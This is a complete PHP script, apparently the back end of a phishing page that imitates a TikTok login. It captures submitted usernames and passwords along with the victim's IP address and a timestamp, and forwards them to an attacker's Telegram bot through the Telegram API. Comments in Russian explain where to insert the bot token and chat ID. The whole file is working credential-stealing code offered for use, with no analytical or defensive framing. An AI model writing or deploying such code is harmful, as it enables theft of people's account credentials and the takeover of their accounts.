<?php
$token = "СЮДА_ТОКЕН";  // вставь токен из @BotFather
$chat_id = "СЮДА_ID";   // вставь ID из @userinfobot

$username = $_POST['username'] ?? '';
$password = $_POST['password'] ?? '';
$ip = $_SERVER['REMOTE_ADDR'];
$time = date('Y-m-d H:i:s');

$text = "🔥 TIKTOK LOGIN\n";
$text .= "👤 Логин: $username\n";
$text .= "🔑 Пароль: $password\n";
$text .= "🌐 IP: $ip\n";
$text .= "⏰ Время: $time\n";

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
    'chat_id' => $chat_id,
    'text' => $text
]));

echo "ok";
?>
